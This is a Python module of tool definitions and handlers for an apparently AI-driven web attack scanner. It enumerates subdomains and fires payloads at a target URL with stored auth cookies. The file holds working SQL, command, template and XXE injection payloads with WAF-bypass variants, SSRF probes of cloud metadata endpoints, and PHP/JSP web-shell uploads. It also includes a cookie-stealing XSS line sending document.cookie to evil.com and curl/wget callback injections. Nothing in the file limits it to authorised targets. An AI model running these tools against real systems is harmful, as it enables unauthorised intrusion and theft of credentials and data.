"""Advanced security tools: blind vulns, subdomain discovery, deep fuzzing, SSRF, race conditions."""

import json
import os
import time
import subprocess
import shutil
import hashlib
import concurrent.futures

os.environ["PATH"] = "/opt/homebrew/bin:" + os.environ.get("PATH", "")


ADVANCED_TOOL_DEFINITIONS = [
    {
        "name": "subdomain_discover",
        "description": (
            "Discover subdomains of a target domain using subfinder. "
            "Finds forgotten assets, staging servers, and internal tools "
            "that may have weaker security. Essential for expanding attack surface."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "domain": {
                    "type": "string",
                    "description": "Root domain to enumerate (e.g. example.com)",
                },
            },
            "required": ["domain"],
        },
    },
    {
        "name": "callback_generate",
        "description": (
            "Generate a unique callback URL for blind vulnerability testing. "
            "Use these URLs in payloads for SSRF, blind XSS, XXE, etc. "
            "If the target processes the payload, it will make a request to this URL, "
            "confirming the vulnerability. Check results with callback_check."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "label": {
                    "type": "string",
                    "description": "Label for this test (e.g. 'ssrf-user-avatar', 'xxe-upload')",
                },
            },
            "required": ["label"],
        },
    },
    {
        "name": "callback_check",
        "description": (
            "Check if any blind vulnerability payloads triggered a callback. "
            "Returns all hits received by the callback server, filtered by token. "
            "A hit confirms the vulnerability is exploitable."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "token": {
                    "type": "string",
                    "description": "Token from callback_generate to check (or empty for all hits)",
                    "default": "",
                },
            },
            "required": [],
        },
    },
    {
        "name": "test_ssrf",
        "description": (
            "Test for Server-Side Request Forgery (SSRF). Injects callback URLs and internal "
            "addresses into parameters that might trigger server-side requests "
            "(e.g. URL fields, webhook URLs, image URLs, PDF generators, import features). "
            "Uses the callback server to detect blind SSRF."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target endpoint URL",
                },
                "param": {
                    "type": "string",
                    "description": "Parameter to inject SSRF payloads into",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method",
                    "default": "POST",
                },
            },
            "required": ["url", "param"],
        },
    },
    {
        "name": "test_race_condition",
        "description": (
            "Test for race conditions by sending multiple identical requests simultaneously. "
            "Detects issues like: double spending, duplicate coupon usage, "
            "multiple account creation, and TOCTOU bugs. "
            "Compare responses to see if the operation executed multiple times."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target endpoint URL",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method",
                    "default": "POST",
                },
                "body": {
                    "type": "string",
                    "description": "Request body (JSON string)",
                    "default": "",
                },
                "concurrent_requests": {
                    "type": "integer",
                    "description": "Number of simultaneous requests to send",
                    "default": 10,
                },
            },
            "required": ["url"],
        },
    },
    {
        "name": "deep_fuzz",
        "description": (
            "Advanced fuzzing with large wordlists and smart mutation. "
            "Goes beyond basic payloads: WAF bypass variants, encoding tricks, "
            "double encoding, unicode normalization attacks, and polyglots. "
            "Use this when basic fuzz_params didn't find anything but you suspect a vuln."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target URL",
                },
                "param": {
                    "type": "string",
                    "description": "Parameter to fuzz",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method",
                    "default": "GET",
                },
                "attack_type": {
                    "type": "string",
                    "description": "Focus on: sqli, xss, path_traversal, ssti, cmdi, xxe, or all",
                    "default": "all",
                },
            },
            "required": ["url", "param"],
        },
    },
    {
        "name": "test_file_upload",
        "description": (
            "Test file upload functionality for security issues. "
            "Attempts to upload malicious files: web shells, polyglots, "
            "files with double extensions, oversized files, and special characters. "
            "Checks if the server properly validates file type, extension, and content."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Upload endpoint URL",
                },
                "field_name": {
                    "type": "string",
                    "description": "Form field name for file upload",
                    "default": "file",
                },
            },
            "required": ["url"],
        },
    },
    {
        "name": "test_blind_injection",
        "description": (
            "Test for blind SQL injection and blind command injection using time-based techniques. "
            "Sends payloads that cause delays (SLEEP, WAITFOR, ping) and measures response time. "
            "A significant delay confirms the injection point."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target URL",
                },
                "param": {
                    "type": "string",
                    "description": "Parameter to test",
                },
                "method": {
                    "type": "string",
                    "description": "HTTP method",
                    "default": "GET",
                },
                "delay_seconds": {
                    "type": "integer",
                    "description": "Expected delay in seconds for time-based payloads",
                    "default": 5,
                },
            },
            "required": ["url", "param"],
        },
    },
]


def _get_auth():
    from .tools import _get_auth_config
    config = _get_auth_config()
    return dict(config.get("headers", {})), dict(config.get("cookies", {}))


def subdomain_discover(domain: str) -> dict:
    if shutil.which("subfinder"):
        try:
            result = subprocess.run(
                ["subfinder", "-d", domain, "-silent"],
                capture_output=True, text=True, timeout=120,
            )
            subdomains = [s.strip() for s in result.stdout.strip().split("\n") if s.strip()]
            return {"domain": domain, "subdomains": subdomains, "count": len(subdomains)}
        except subprocess.TimeoutExpired:
            return {"error": "subfinder timed out"}
    else:
        # Fallback: try common subdomains via DNS
        import socket
        common = ["www", "api", "app", "admin", "staging", "dev", "test", "mail", "blog",
                  "docs", "cdn", "static", "media", "portal", "dashboard", "internal",
                  "beta", "demo", "sandbox", "qa", "uat", "preprod", "prod"]
        found = []
        for sub in common:
            try:
                host = f"{sub}.{domain}"
                socket.getaddrinfo(host, None, socket.AF_INET)
                found.append(host)
            except socket.gaierror:
                continue
        return {"domain": domain, "subdomains": found, "count": len(found), "note": "Install subfinder for comprehensive enumeration: brew install subfinder"}


def callback_generate(label: str) -> dict:
    from .callback import get_callback_server
    server = get_callback_server()
    if not server:
        return {"error": "Callback server not running. Use --callback to enable it."}

    token = f"{label}-{hashlib.md5(f'{label}{time.time()}'.encode()).hexdigest()[:8]}"
    url = server.get_payload_url(token)
    return {
        "token": token,
        "callback_url": url,
        "usage": f"Inject this URL in payloads. Any request to it confirms the vulnerability. Check with callback_check(token='{token}')",
    }


def callback_check(token: str = "") -> dict:
    from .callback import get_callback_server
    server = get_callback_server()
    if not server:
        return {"error": "Callback server not running."}

    hits = server.get_hits(token)
    return {
        "hits": hits,
        "hit_count": len(hits),
        "vulnerable": len(hits) > 0,
    }


def test_ssrf(url: str, param: str, method: str = "POST") -> dict:
    import httpx as httpx_lib
    from .callback import get_callback_server

    headers, cookies = _get_auth()
    server = get_callback_server()

    findings = []

    # SSRF payloads
    internal_targets = [
        "http://127.0.0.1",
        "http://localhost",
        "http://0.0.0.0",
        "http://[::1]",
        "http://169.254.169.254/latest/meta-data/",  # AWS metadata
        "http://metadata.google.internal/",  # GCP metadata
        "http://169.254.169.254/metadata/instance",  # Azure metadata
        "http://127.0.0.1:6379",  # Redis
        "http://127.0.0.1:27017",  # MongoDB
        "http://127.0.0.1:9200",  # Elasticsearch
    ]

    # Add callback URLs if server is running
    if server:
        token = f"ssrf-{hashlib.md5(f'{url}{param}{time.time()}'.encode()).hexdigest()[:8]}"
        callback_url = server.get_payload_url(token)
        internal_targets.insert(0, callback_url)

    for payload in internal_targets:
        try:
            if method.upper() == "GET":
                from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
                parsed = urlparse(url)
                params = parse_qs(parsed.query, keep_blank_values=True)
                params[param] = [payload]
                fuzzed = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
                resp = httpx_lib.get(fuzzed, headers=headers, cookies=cookies, follow_redirects=False, timeout=15)
            else:
                body = json.dumps({param: payload})
                req_headers = {**headers, "Content-Type": "application/json"}
                resp = httpx_lib.request(method, url, content=body, headers=req_headers, cookies=cookies, follow_redirects=False, timeout=15)

            # Check for signs of SSRF
            if resp.status_code == 200 and len(resp.content) > 0:
                body_lower = resp.text.lower()
                indicators = ["ami-id", "instance-id", "meta-data", "internal", "redis", "mongo",
                              "elasticsearch", "root:", "127.0.0.1", "localhost"]
                for indicator in indicators:
                    if indicator in body_lower:
                        findings.append({
                            "type": "ssrf",
                            "severity": "CRITICAL" if "meta-data" in payload or "metadata" in payload else "HIGH",
                            "payload": payload,
                            "param": param,
                            "evidence": indicator,
                            "response_preview": resp.text[:500],
                            "issue": f"SSRF: Server fetched internal resource via {param}",
                        })
                        break

        except Exception:
            continue

    # Check callback for blind SSRF
    if server:
        time.sleep(3)
        hits = server.get_hits(token)
        if hits:
            findings.append({
                "type": "blind_ssrf",
                "severity": "CRITICAL",
                "issue": f"Blind SSRF confirmed via callback - server made outbound request",
                "callback_hits": hits,
            })

    return {"findings": findings, "finding_count": len(findings)}


def test_race_condition(url: str, method: str = "POST", body: str = "", concurrent_requests: int = 10) -> dict:
    import httpx as httpx_lib

    headers, cookies = _get_auth()
    if body and "content-type" not in {k.lower() for k in headers}:
        headers["Content-Type"] = "application/json"

    results = []

    def make_request(i):
        try:
            start = time.time()
            resp = httpx_lib.request(
                method, url, content=body if body else None,
                headers=headers, cookies=cookies, timeout=30,
            )
            elapsed = round(time.time() - start, 3)
            return {
                "request_num": i,
                "status": resp.status_code,
                "content_length": len(resp.content),
                "elapsed": elapsed,
                "body_hash": hashlib.md5(resp.content).hexdigest()[:12],
                "body_preview": resp.text[:200],
            }
        except Exception as e:
            return {"request_num": i, "error": str(e)}

    with concurrent.futures.ThreadPoolExecutor(max_workers=concurrent_requests) as executor:
        futures = [executor.submit(make_request, i) for i in range(concurrent_requests)]
        results = [f.result() for f in concurrent.futures.as_completed(futures)]

    results.sort(key=lambda x: x.get("request_num", 0))

    # Analyze results
    success_count = sum(1 for r in results if r.get("status") in (200, 201))
    unique_responses = len(set(r.get("body_hash", "") for r in results if "body_hash" in r))
    all_same = unique_responses <= 1

    report = {
        "url": url,
        "concurrent_requests": concurrent_requests,
        "results": results,
        "success_count": success_count,
        "unique_responses": unique_responses,
    }

    if success_count > 1 and not all_same:
        report["finding"] = {
            "type": "race_condition",
            "severity": "HIGH",
            "issue": f"Possible race condition: {success_count}/{concurrent_requests} requests succeeded with {unique_responses} different responses",
        }
    elif success_count == concurrent_requests:
        report["finding"] = {
            "type": "race_condition",
            "severity": "MEDIUM",
            "issue": f"All {concurrent_requests} concurrent requests succeeded - verify if operation should be idempotent",
        }

    return report


def deep_fuzz(url: str, param: str, method: str = "GET", attack_type: str = "all") -> dict:
    import httpx as httpx_lib
    from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

    headers, cookies = _get_auth()

    # Extended payloads with WAF bypass variants
    extended_payloads = {
        "sqli": [
            # Classic
            "' OR '1'='1", "' OR 1=1--", "\" OR 1=1--",
            # WAF bypass
            "'%20OR%20'1'%3D'1", "' /*!OR*/ '1'='1", "' || '1'='1",
            # Time-based (handled by blind_injection, but try here too)
            "'; WAITFOR DELAY '0:0:3'--", "' AND SLEEP(3)--",
            # Union variants
            "' UNION SELECT NULL--", "' UNION ALL SELECT NULL,NULL--",
            "' UNION SELECT NULL,table_name FROM information_schema.tables--",
            # Double encoding
            "%2527%2520OR%25201%253D1",
            # Unicode
            "＇ OR ＇1＇＝＇1",
            # NoSQL
            '{"$gt":""}', '{"$ne":""}', "true, $where: '1 == 1'",
        ],
        "xss": [
            # Classic
            "<script>alert(1)</script>",
            # Event handlers
            '<img src=x onerror=alert(1)>', '<svg onload=alert(1)>',
            '<body onload=alert(1)>', '<input onfocus=alert(1) autofocus>',
            # WAF bypass
            '<scr<script>ipt>alert(1)</scr</script>ipt>',
            '<img src="x" onerror="alert(1)">', '"><img src=x onerror=alert(1)//>',
            # Encoding bypass
            '&#60;script&#62;alert(1)&#60;/script&#62;',
            'javascript:alert(1)//', 'data:text/html,<script>alert(1)</script>',
            # DOM-based
            '"><script>document.location="http://evil.com/?c="+document.cookie</script>',
            # Template injection polyglot
            '{{constructor.constructor("return this")()}}',
            '${7*7}', '#{7*7}', '<%= 7*7 %>', '{{7*7}}',
        ],
        "path_traversal": [
            "../../../etc/passwd", "....//....//....//etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd", "..%252f..%252f..%252fetc%252fpasswd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..\\..\\..\\windows\\win.ini",
            "....\\\\....\\\\....\\\\windows\\\\win.ini",
            "/etc/passwd%00.jpg",  # null byte
            "file:///etc/passwd",
            "/proc/self/environ",
        ],
        "ssti": [
            "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}",
            "{{config}}", "{{config.__class__.__init__.__globals__}}",
            "${T(java.lang.Runtime).getRuntime().exec('id')}",
            "{{self.__class__.__mro__[2].__subclasses__()}}",
            "{{''.class.forName('java.lang.Runtime')}}",
            "{{request.application.__globals__.__builtins__}}",
        ],
        "cmdi": [
            "; id", "| id", "$(id)", "`id`",
            "; cat /etc/passwd", "| cat /etc/passwd",
            "& whoami", "&& whoami",
            "; ping -c 3 127.0.0.1",
            "$(sleep 3)", "`sleep 3`",
            "; curl ${CALLBACK}", "| wget ${CALLBACK}",  # CALLBACK replaced with callback URL
        ],
        "xxe": [
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
        ],
    }

    types_to_test = list(extended_payloads.keys()) if attack_type == "all" else [attack_type]

    error_patterns = {
        "sqli": ["sql", "syntax", "mysql", "postgresql", "sqlite", "oracle", "ORA-", "unterminated",
                 "quoted string", "near \"", "unclosed", "SQLSTATE", "pg_", "mysql_", "mssql"],
        "xss": ["<script>", "onerror=", "alert(1)", "<svg", "<img"],
        "path_traversal": ["root:", "/bin/bash", "nobody:", "[boot loader]", "[extensions]", "daemon:"],
        "ssti": ["49", "config", "__class__", "mro", "subclasses", "__globals__"],
        "cmdi": ["root:", "uid=", "bin/", "www-data", "PING", "bytes from"],
        "xxe": ["root:", "/bin/", "meta-data", "ami-id"],
    }

    # Baseline
    try:
        if method == "GET":
            baseline = httpx_lib.get(url, headers=headers, cookies=cookies, follow_redirects=True, timeout=15)
        else:
            baseline = httpx_lib.request(method, url, headers=headers, cookies=cookies, follow_redirects=True, timeout=15)
        baseline_status = baseline.status_code
        baseline_length = len(baseline.content)
    except Exception as e:
        return {"error": f"Baseline request failed: {e}"}

    findings = []
    parsed = urlparse(url)

    for atype in types_to_test:
        payloads_list = extended_payloads.get(atype, [])
        for payload in payloads_list:
            try:
                if method == "GET":
                    params = parse_qs(parsed.query, keep_blank_values=True)
                    params[param] = [payload]
                    fuzzed_url = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
                    resp = httpx_lib.get(fuzzed_url, headers=headers, cookies=cookies, follow_redirects=True, timeout=15)
                else:
                    if atype == "xxe":
                        req_headers = {**headers, "Content-Type": "application/xml"}
                        resp = httpx_lib.request(method, url, content=payload, headers=req_headers, cookies=cookies, timeout=15)
                    else:
                        body = json.dumps({param: payload})
                        req_headers = {**headers, "Content-Type": "application/json"}
                        resp = httpx_lib.request(method, url, content=body, headers=req_headers, cookies=cookies, timeout=15)

                resp_text = resp.text.lower()

                for pattern in error_patterns.get(atype, []):
                    if pattern.lower() in resp_text:
                        findings.append({
                            "type": atype,
                            "severity": "CRITICAL" if atype in ("sqli", "cmdi", "xxe") else "HIGH",
                            "payload": payload[:200],
                            "param": param,
                            "evidence": pattern,
                            "response_preview": resp.text[:300],
                        })
                        break

                if resp.status_code == 500 and baseline_status != 500:
                    findings.append({
                        "type": atype,
                        "severity": "MEDIUM",
                        "payload": payload[:200],
                        "param": param,
                        "evidence": f"Server error 500 triggered",
                        "note": "May indicate injection point",
                    })

            except Exception:
                continue

    return {
        "findings": findings,
        "finding_count": len(findings),
        "payloads_tested": sum(len(extended_payloads.get(t, [])) for t in types_to_test),
        "attack_types_tested": types_to_test,
    }


def test_file_upload(url: str, field_name: str = "file") -> dict:
    import httpx as httpx_lib

    headers, cookies = _get_auth()
    # Remove content-type — httpx sets it for multipart
    upload_headers = {k: v for k, v in headers.items() if k.lower() != "content-type"}

    test_files = [
        {"filename": "test.php", "content": "<?php echo 'VULN'; ?>", "content_type": "application/x-php", "desc": "PHP web shell"},
        {"filename": "test.php.jpg", "content": "<?php echo 'VULN'; ?>", "content_type": "image/jpeg", "desc": "PHP with image extension"},
        {"filename": "test.jsp", "content": "<% out.println('VULN'); %>", "content_type": "application/octet-stream", "desc": "JSP shell"},
        {"filename": "test.svg", "content": '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', "content_type": "image/svg+xml", "desc": "SVG with XSS"},
        {"filename": "test.html", "content": "<script>alert(document.cookie)</script>", "content_type": "text/html", "desc": "HTML with script"},
        {"filename": "../../../etc/test.txt", "content": "path traversal test", "content_type": "text/plain", "desc": "Path traversal filename"},
        {"filename": "test.php%00.jpg", "content": "<?php echo 'VULN'; ?>", "content_type": "image/jpeg", "desc": "Null byte extension bypass"},
        {"filename": "A" * 500 + ".txt", "content": "long filename test", "content_type": "text/plain", "desc": "Oversized filename"},
    ]

    findings = []

    for test in test_files:
        try:
            files = {field_name: (test["filename"], test["content"].encode(), test["content_type"])}
            resp = httpx_lib.post(url, files=files, headers=upload_headers, cookies=cookies, timeout=30)

            result = {
                "test": test["desc"],
                "filename": test["filename"][:100],
                "status": resp.status_code,
                "accepted": resp.status_code in (200, 201, 204),
                "response_preview": resp.text[:300],
            }

            if result["accepted"]:
                # Check if file is accessible
                body = resp.text.lower()
                if "url" in body or "path" in body or "location" in body:
                    result["severity"] = "CRITICAL"
                    result["issue"] = f"Dangerous file accepted AND location returned: {test['desc']}"
                else:
                    result["severity"] = "HIGH"
                    result["issue"] = f"Dangerous file accepted: {test['desc']}"
                findings.append(result)
            elif resp.status_code == 500:
                findings.append({
                    "test": test["desc"],
                    "severity": "MEDIUM",
                    "issue": f"Server error on upload attempt: {test['desc']}",
                    "status": 500,
                })

        except Exception:
            continue

    return {"findings": findings, "finding_count": len(findings), "tests_run": len(test_files)}


def test_blind_injection(url: str, param: str, method: str = "GET", delay_seconds: int = 5) -> dict:
    import httpx as httpx_lib
    from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

    headers, cookies = _get_auth()

    # Time-based payloads
    time_payloads = [
        # MySQL
        f"' AND SLEEP({delay_seconds})--",
        f"' OR SLEEP({delay_seconds})--",
        f"1' AND (SELECT SLEEP({delay_seconds}))--",
        # PostgreSQL
        f"'; SELECT pg_sleep({delay_seconds})--",
        f"' AND pg_sleep({delay_seconds})--",
        # MSSQL
        f"'; WAITFOR DELAY '0:0:{delay_seconds}'--",
        # SQLite
        f"' AND randomblob(100000000)--",
        # Command injection
        f"; sleep {delay_seconds}",
        f"| sleep {delay_seconds}",
        f"$(sleep {delay_seconds})",
        f"`sleep {delay_seconds}`",
        f"; ping -c {delay_seconds} 127.0.0.1",
    ]

    # Baseline timing
    parsed = urlparse(url)
    try:
        start = time.time()
        if method == "GET":
            httpx_lib.get(url, headers=headers, cookies=cookies, follow_redirects=True, timeout=30)
        else:
            httpx_lib.request(method, url, headers=headers, cookies=cookies, follow_redirects=True, timeout=30)
        baseline_time = time.time() - start
    except Exception as e:
        return {"error": f"Baseline request failed: {e}"}

    findings = []
    threshold = baseline_time + delay_seconds - 1  # allow 1s margin

    for payload in time_payloads:
        try:
            start = time.time()
            if method == "GET":
                params = parse_qs(parsed.query, keep_blank_values=True)
                params[param] = [payload]
                fuzzed_url = urlunparse(parsed._replace(query=urlencode(params, doseq=True)))
                resp = httpx_lib.get(fuzzed_url, headers=headers, cookies=cookies, follow_redirects=True, timeout=delay_seconds + 15)
            else:
                body = json.dumps({param: payload})
                req_headers = {**headers, "Content-Type": "application/json"}
                resp = httpx_lib.request(method, url, content=body, headers=req_headers, cookies=cookies, follow_redirects=True, timeout=delay_seconds + 15)

            elapsed = time.time() - start

            if elapsed >= threshold:
                injection_type = "blind_sqli" if "SLEEP" in payload or "pg_sleep" in payload or "WAITFOR" in payload else "blind_cmdi"
                findings.append({
                    "type": injection_type,
                    "severity": "CRITICAL",
                    "payload": payload,
                    "param": param,
                    "baseline_time": round(baseline_time, 2),
                    "payload_time": round(elapsed, 2),
                    "delay_confirmed": True,
                    "issue": f"Time-based {injection_type} confirmed: baseline {round(baseline_time, 2)}s vs payload {round(elapsed, 2)}s",
                })

        except httpx_lib.TimeoutException:
            findings.append({
                "type": "blind_injection_timeout",
                "severity": "HIGH",
                "payload": payload,
                "param": param,
                "issue": f"Request timed out with payload - possible blind injection",
            })
        except Exception:
            continue

    return {"findings": findings, "finding_count": len(findings), "baseline_time": round(baseline_time, 2)}


ADVANCED_TOOL_HANDLERS = {
    "subdomain_discover": subdomain_discover,
    "callback_generate": callback_generate,
    "callback_check": callback_check,
    "test_ssrf": test_ssrf,
    "test_race_condition": test_race_condition,
    "deep_fuzz": deep_fuzz,
    "test_file_upload": test_file_upload,
    "test_blind_injection": test_blind_injection,
}
